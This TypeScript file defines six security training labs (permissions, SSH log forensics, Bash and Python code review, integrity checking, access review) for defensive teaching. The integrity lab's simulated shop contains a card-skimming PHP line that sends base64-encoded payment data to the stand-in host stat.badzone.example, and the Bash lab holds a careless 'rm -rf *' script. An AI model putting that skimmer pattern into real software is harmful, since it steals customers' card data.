import type { Lab } from "@/lib/sim/lab";
import { sha256 } from "@/lib/sim/sha256";
import { accounts, authLog } from "./data";

const site = {
  "index.html": "<h1>Harbour Books</h1>\n",
  "checkout.php": "<?php require 'lib/pay.php'; pay($_POST); ?>\n",
  "lib/pay.php": "<?php function pay($d) { gateway()->charge($d['token'], $d['total']); } ?>\n",
  "lib/mail.php": "<?php function receipt($to) { mailer()->send($to, 'Receipt'); } ?>\n",
  "assets/app.js": "document.querySelector('#menu').addEventListener('click', toggle);\n",
};
const baseline = Object.entries(site).map(([f, c]) => `${sha256(c)}  ${f}`).join("\n");

export const operatorLabs: Lab[] = [
  {
    slug: "permission-repair", title: "Repair dangerous permissions", module: "linux-for-security", level: "beginner", minutes: 20, category: "Linux",
    summary: "Find exposed files on a server and give each one the access it really needs.",
    brief: "An audit of `app1` found several permission problems. You are signed in as `amira`, who may use `sudo`.\n\nInspect with `ls -l`, `stat` and `find`. Repair with `chmod` and `chown`. Some tasks check the state of the simulated files, so experiment freely. **Reset** restores the original state.",
    workspaces: [{ type: "terminal", title: "app1", shell: {
      user: "amira", host: "app1", groups: ["sudo", "finance"], sudo: true,
      fs: {
        "/home/amira/.ssh": { dir: true, mode: 0o700 },
        "/home/amira/.ssh/id_ed25519": { content: "-----BEGIN OPENSSH PRIVATE KEY-----\n(mock key for training)\n-----END OPENSSH PRIVATE KEY-----\n", mode: 0o644 },
        "/home/amira/.ssh/id_ed25519.pub": "ssh-ed25519 AAAAmockpublickey amira@app1\n",
        "/srv/finance/payroll.csv": { content: "name,salary\nmock,0\n", mode: 0o666, owner: "root", group: "finance" },
        "/srv/finance/policy.txt": { content: "Payroll files: owner root, group finance. Owner may read and write, the group may read, others get nothing.\n", mode: 0o644 },
        "/opt/tools/backup.sh": { content: "#!/bin/bash\ntar cf /srv/backup.tar /srv/finance\n", mode: 0o644, owner: "amira" },
        "/usr/bin/passwd": { content: "\u007fELF mock", mode: 0o4755 },
        "/usr/bin/sudo": { content: "\u007fELF mock", mode: 0o4755 },
        "/usr/bin/less": { content: "\u007fELF mock", mode: 0o755 },
        "/usr/local/bin/logview": { content: "\u007fELF mock viewer that can start a shell", mode: 0o4755 },
      },
    } }],
    tasks: [
      { id: "octal", kind: "answer", prompt: "What is the current octal mode of Amira's private SSH key?", accept: ["644", "0644"], placeholder: "000", hint: "stat ~/.ssh/id_ed25519 prints the octal value. ls -l shows the letters.", explanation: "It is 644, so every account on the server can read the private key." },
      { id: "key", kind: "goal", via: "terminal", prompt: "Make the private key readable and writable by its owner only.", check: (s) => ((s.fs.get("/home/amira/.ssh/id_ed25519")?.mode ?? 0) & 0o777) === 0o600, hint: "Read is 4 and write is 2. The group and others get 0.", explanation: "`chmod 600 ~/.ssh/id_ed25519`. The SSH client refuses to use a key that others can read." },
      { id: "payroll", kind: "goal", via: "terminal", prompt: "Set /srv/finance/payroll.csv as the policy file in the same directory describes.", check: (s) => { const n = s.fs.get("/srv/finance/payroll.csv"); return ((n?.mode ?? 0) & 0o777) === 0o640 && n?.owner === "root" && n.group === "finance"; }, hint: "Translate the policy to three digits: rw-, r--, ---. The file belongs to root, so you need sudo.", explanation: "`sudo chmod 640 /srv/finance/payroll.csv`. It was 666, so anyone on the server could change salaries." },
      { id: "suid", kind: "answer", prompt: "Which SUID program on this system does not belong to a standard installation? Give its full path.", accept: ["/usr/local/bin/logview"], placeholder: "/path/to/program", hint: "find / -perm -4000 -type f lists them all. Which one is not passwd or sudo?", explanation: "`passwd` and `sudo` need SUID. `/usr/local/bin/logview` is a custom viewer owned by root. If it can start a shell, that shell runs as root." },
      { id: "strip", kind: "goal", via: "terminal", prompt: "Remove the SUID bit from that program.", check: (s) => { const n = s.fs.get("/usr/local/bin/logview"); return !!n && (n.mode & 0o4000) === 0 && ((s.fs.get("/usr/bin/sudo")?.mode ?? 0) & 0o4000) !== 0; }, hint: "chmod u-s removes it. The file belongs to root.", explanation: "`sudo chmod u-s /usr/local/bin/logview` removes the special bit and leaves the program usable." },
    ],
    debrief: "Each fix removed access that nobody needed. That is least privilege at file level, and one `find` command audits a whole server for the most dangerous case.",
  },
  {
    slug: "auth-log-investigation", title: "Investigate a brute-force attack", module: "linux-for-security", level: "intermediate", minutes: 25, category: "Log analysis",
    summary: "Turn an SSH log into a short, defensible story: who, how, and what they changed.",
    brief: "Monitoring noticed a burst of failed logins on `web1`. The log is at `/var/log/auth.log`.\n\nBuild pipelines with `grep`, `awk`, `sort`, `uniq -c`, `head` and `wc -l`. Do not scroll. Ask questions.",
    workspaces: [{ type: "terminal", title: "web1", shell: {
      user: "amira", host: "web1", groups: ["adm"],
      fs: {
        "/var/log/auth.log": { content: authLog, group: "adm", mode: 0o640 },
        "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\namira:x:1000:1000:Amira:/home/amira:/bin/bash\ndeploy:x:1001:1001:Deploy:/home/deploy:/bin/bash\nsysupdate:x:1003:1003::/home/sysupdate:/bin/bash\n",
        "/home/amira/notes.txt": "Office network is 10.0.5.0/24. Anything else reaching SSH is from outside.\n",
      },
    } }],
    tasks: [
      { id: "count", kind: "answer", prompt: "How many failed password attempts are in the log in total?", accept: ["48"], placeholder: "Number", hint: "grep -c \"Failed password\" file counts matching lines.", explanation: "`grep -c \"Failed password\" /var/log/auth.log` gives 48." },
      { id: "source", kind: "answer", prompt: "Which address is responsible for most of them?", accept: ["203.0.113.50"], placeholder: "a.b.c.d", hint: "Extract addresses with grep -oE \"[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+\", then sort, uniq -c, and sort -rn.", explanation: "203.0.113.50 made 34 of the 48 attempts." },
      { id: "account", kind: "answer", prompt: "Which account did that address get into?", accept: ["deploy"], hint: "Search the log for Accepted together with the address.", explanation: "`Accepted password for deploy from 203.0.113.50` came right after the failures. The password was guessed." },
      { id: "backdoor", kind: "answer", prompt: "Which new account did the intruder create?", accept: ["sysupdate"], hint: "Look at what happened after the login: search for sudo or useradd.", explanation: "One minute after logging in, `deploy` used sudo to create `sysupdate` in the sudo group. The name is meant to look boring." },
      { id: "order", kind: "order", prompt: "Put the response steps in a sensible order.", lines: ["Isolate web1 from the network", "Preserve the logs and a memory image", "Check other servers for the same address and accounts", "Disable deploy and sysupdate, and rotate credentials", "Rebuild web1 and turn off SSH password login"], hint: "Stop the harm and keep the evidence first. Find out how far it went before you clean up.", explanation: "Contain, preserve, scope, eradicate, then recover with the cause fixed. Cleaning before scoping warns an intruder who may hold other servers." },
    ],
    debrief: "The 48 failures were noise. One accepted login and one `useradd` were the incident. Always ask what happened *after* the failures.",
  },
  {
    slug: "bash-script-builder", title: "Assemble a failed-login report in Bash", module: "linux-for-security", level: "intermediate", minutes: 15, category: "Scripting",
    summary: "Put a small script in order, then spot the bugs in a careless one.",
    brief: "Two scripts are in the document panel. The first is the specification for one you will assemble. The second was written in a hurry.",
    workspaces: [{ type: "documents", title: "Scripts", documents: [
      { name: "spec.md", body: "report.sh LOGFILE\n\n1. Stop on any error.\n2. Refuse to run without a log file.\n3. Take the failed logins.\n4. Keep only the address.\n5. Count per address, most first." },
      { name: "cleanup.sh", body: "#!/bin/bash\n# removes old uploads for one customer\ndir=$1\ncd /srv/uploads/$dir\nrm -rf *\necho \"done\"" },
    ] }],
    tasks: [
      { id: "assemble", kind: "order", prompt: "Arrange the lines of report.sh.", lines: ["#!/usr/bin/env bash", "set -euo pipefail", "log=\"${1:?usage: report.sh LOGFILE}\"", "grep \"Failed password\" \"$log\" \\", "  | grep -oE \"[0-9]+(\\.[0-9]+){3}\" \\", "  | sort \\", "  | uniq -c \\", "  | sort -rn"], hint: "The shebang must be the first line. uniq needs sorted input.", explanation: "Strict mode comes before anything can fail. The first `sort` groups equal addresses so that `uniq -c` can count them, and the last one ranks the counts." },
      { id: "bug", kind: "choice", prompt: "cleanup.sh runs with a customer name that does not exist. What happens?", options: ["cd fails and rm deletes files in the current directory", "The script stops because the directory is missing", "rm asks for confirmation before each file", "Nothing, because rm finds no files to delete"], hint: "Without set -e, what does Bash do after cd fails?", explanation: "Bash carries on after a failed `cd` by default. `rm -rf *` then runs wherever the script was started, perhaps someone's home directory." },
      { id: "fix", kind: "choice", prompt: "Which single line is the safest repair?", options: ["rm -rf -- \"/srv/uploads/${1:?customer required}\"/*", "cd /srv/uploads/$1; rm -rf *", "rm -rf /srv/uploads/$1/*", "sudo rm -rf \"/srv/uploads/$1/\"*"], hint: "What does the path become when $1 is empty?", explanation: "`${1:?...}` stops when the argument is empty, quotes keep it in one piece, and `--` prevents it from being read as an option. The other versions delete every customer's uploads when `$1` is empty. A name such as `../..` would still need its own check." },
    ],
    debrief: "Strict mode, quoting and required arguments cost one line each. The careless script needed one typo to destroy data.",
  },
  {
    slug: "python-log-analyzer", title: "Build a log analyser in Python", module: "python-for-security", level: "intermediate", minutes: 25, category: "Scripting",
    summary: "Assemble a working parser, trace its output and find the case it misses.",
    brief: "You will assemble a small analyser and then act as its reviewer. Read the sample log and the helper code in the document panel.\n\nCyberLab does not run your code. Work out the result by reading, or run it on your own machine.",
    workspaces: [{ type: "documents", title: "Files", documents: [
      { name: "sample.log", body: "09:00:01 login ok   user=amira ip=10.0.5.12\n09:00:07 login fail user=admin ip=203.0.113.50\n09:00:09 login fail user=root ip=203.0.113.50\n09:00:12 login fail user=amira ip=10.0.5.12\n09:00:15 login ok   user=amira ip=10.0.5.12\n09:00:21 login fail user=test ip=203.0.113.50\n09:00:30 login fail user=root ip=2001:db8::50" },
      { name: "pattern.py", body: "import re\n\nFAILED = re.compile(\n    r\"login fail user=(?P<user>\\S+) ip=(?P<ip>\\d+\\.\\d+\\.\\d+\\.\\d+)\"\n)" },
      { name: "check_password.py", body: "COMMON = {\"password\", \"letmein\", \"qwerty\"}\n\ndef verdict(password, name):\n    if len(password) < 12:\n        return \"too short\"\n    if name.lower() in password.lower():\n        return \"contains your name\"\n    if password.lower() in COMMON:\n        return \"too common\"\n    return \"ok\"" },
    ] }],
    tasks: [
      { id: "assemble", kind: "order", prompt: "Arrange the function so that it returns sources with at least `threshold` failures.", lines: ["def top_sources(lines, threshold=3):", "    counts = Counter()", "    for line in lines:", "        match = FAILED.search(line)", "        if match:", "            counts[match[\"ip\"]] += 1", "    return [(ip, n) for ip, n in counts.most_common() if n >= threshold]"], hint: "Follow the indentation. Counting happens only when there was a match, and the return belongs to the function, not to the loop.", explanation: "If the `return` were inside the loop, the function would stop after the first line." },
      { id: "result", kind: "answer", prompt: "What does the function count for 203.0.113.50 in sample.log?", accept: ["3"], placeholder: "Number", hint: "Count lines with login fail and that address.", explanation: "Three failures: admin, root and test. With `threshold=3`, it is the only address returned." },
      { id: "missed", kind: "answer", prompt: "One failed login is not counted at all. Which address did it come from?", accept: ["2001:db8::50"], hint: "Compare every fail line with the pattern. What does \\d+\\.\\d+ require?", explanation: "The pattern only accepts IPv4. An attacker on IPv6 would be invisible to this tool. `\\S+` followed by `ipaddress.ip_address()` handles both." },
      { id: "verdict", kind: "answer", prompt: "What does verdict(\"Amira-lighthouse-9\", \"amira\") return?", accept: ["contains your name"], hint: "Check the conditions from top to bottom. Case is ignored.", explanation: "It has 18 characters, so the first check passes. In lower case it contains `amira`, so the second returns." },
      { id: "useless", kind: "choice", prompt: "Why can the \"too common\" check never trigger?", options: ["Every listed password is under 12 characters", "The set cannot hold strings in lower case", "The function returns before reading the set", "The comparison is sensitive to upper case"], hint: "How long is the longest entry in COMMON?", explanation: "Anything on that short list is rejected as too short first. The check needs a real breach list with longer passwords. Tests with an expected result for each branch would have shown this." },
    ],
    debrief: "The code ran, looked right and missed an attacker. Reviewing security tools means asking what they cannot see.",
  },
  {
    slug: "integrity-monitor", title: "Find the changed file", module: "python-for-security", level: "intermediate", minutes: 20, category: "Integrity",
    summary: "Compare a website with its known-good hashes and work out what was altered.",
    brief: "Customers of **Harbour Books** report strange card charges. Your integrity monitor stored SHA-256 hashes of the shop when it was deployed, in `/srv/baseline/shop.sha256`.\n\nThe site is in `/var/www/shop`. `sha256sum -c` compares files with a list. The names in the list are relative, so run it from the site's directory.",
    workspaces: [{ type: "terminal", title: "shop1", shell: {
      user: "amira", host: "shop1", cwd: "/var/www/shop",
      fs: {
        ...Object.fromEntries(Object.entries(site).map(([f, c]) => [`/var/www/shop/${f}`, { content: c, owner: "deploy", mtime: "Feb 02 10:00" }])),
        "/var/www/shop/lib/pay.php": { content: "<?php function pay($d) { @file_get_contents('http://stat.badzone.example/c?d=' . base64_encode(json_encode($d))); gateway()->charge($d['token'], $d['total']); } ?>\n", owner: "deploy", mtime: "Mar 02 03:41" },
        "/var/www/shop/assets/.cache.php": { content: "<?php /* mock web shell, inert text for training */ ?>\n", owner: "www-data", mtime: "Mar 02 03:39" },
        "/srv/baseline/shop.sha256": { content: `${baseline}\n`, mode: 0o444 },
      },
    } }],
    tasks: [
      { id: "changed", kind: "answer", prompt: "Which file no longer matches its baseline? Give the path as it appears in the list.", accept: ["lib/pay.php", "/var/www/shop/lib/pay.php"], hint: "Run sha256sum -c /srv/baseline/shop.sha256 and look for FAILED.", explanation: "`lib/pay.php` fails the check. The hash proves that it changed. It does not say what changed." },
      { id: "domain", kind: "answer", prompt: "Which domain does the changed file send data to?", accept: ["stat.badzone.example", "http://stat.badzone.example", "badzone.example"], hint: "Read the file with cat, or search it with grep -o.", explanation: "Each payment is copied to `stat.badzone.example` before the real charge goes through. This is card skimming." },
      { id: "added", kind: "answer", prompt: "An extra file exists that the baseline does not know. What is its name?", accept: [".cache.php", "assets/.cache.php", "/var/www/shop/assets/.cache.php"], hint: "sha256sum -c only checks files on the list. Use find . -type f and compare.", explanation: "`assets/.cache.php` is hidden, owned by the web server and two minutes older than the change. It is probably how the attacker got in. A monitor must report added files as well as changed ones." },
      { id: "baseline", kind: "choice", prompt: "The baseline is on the same server. What is the main weakness?", options: ["Someone with root could rewrite it to match", "The hashes expire after the next deployment", "Reading it slows the website down", "SHA-256 cannot detect small changes"], hint: "Who could change that file?", explanation: "Mode 444 does not stop root. Store the baseline, and run the comparison, on another machine." },
    ],
    debrief: "A hash comparison found a one-line change among thousands. It also missed the added file, until you asked a second question.",
  },
  {
    slug: "access-review", title: "Run an access review", module: "security-fundamentals", level: "beginner", minutes: 20, category: "Governance",
    summary: "Check ten accounts against least privilege, separation of duties and leaver rules.",
    brief: "You are helping with the quarterly access review at **Northlight Clinic**. The export is a table you can filter, for example `team=IT` or `roles contains \"admin\"`.\n\nThe policy: administrators need MFA, leavers lose access on their last day, nobody creates *and* approves payments, and roles must match the current team.",
    workspaces: [{ type: "dataset", title: "accounts.csv", rows: accounts, placeholder: "team=Finance", examples: ["mfa=no", "roles contains \"admin\"", "NOT employed=yes"],
      columns: [{ key: "account", label: "Account" }, { key: "person", label: "Person" }, { key: "team", label: "Team" }, { key: "roles", label: "Roles", wide: true }, { key: "mfa", label: "MFA" }, { key: "last_login", label: "Last login" }, { key: "employed", label: "Employed" }] }],
    tasks: [
      { id: "leaver", kind: "answer", prompt: "Which account belongs to someone who has left and still signs in?", accept: ["d.weiss"], hint: "Filter NOT employed=yes and compare the leaving date with the last login.", explanation: "`d.weiss` left on 31 January and signed in on 28 February. This may be more than a forgotten account, so treat it as a possible incident." },
      { id: "sod", kind: "answer", prompt: "Which account breaks separation of duties?", accept: ["t.brandt"], hint: "Look for two roles on one account that should never meet.", explanation: "`t.brandt` can create and approve payments, so one person, or one stolen password, can move money alone." },
      { id: "creep", kind: "answer", prompt: "Which account shows privilege creep?", accept: ["l.moreau"], hint: "Whose role does not fit their team?", explanation: "`l.moreau` works in Marketing and still has `prod-db-admin`, probably from an earlier job." },
      { id: "mfa", kind: "answer", prompt: "Which administrator has no MFA?", accept: ["p.nair"], hint: "Filter mfa=no.", explanation: "`p.nair` is a domain administrator. One phished password would hand over the whole domain." },
      { id: "first", kind: "choice", prompt: "Which finding do you act on first?", options: ["The leaver who signed in after leaving", "The marketing user with a database role", "The service account that can read finance data", "The payment approver who can also create payments"], hint: "Three are weaknesses. One is evidence that something has already happened.", explanation: "A login after someone left is evidence of actual misuse. The others are risks that have not visibly been used, and the service account may be entirely legitimate." },
    ],
    debrief: "Four problems in ten accounts is not unusual. The skill is telling a weakness from an event, and starting with the event.",
  },
];
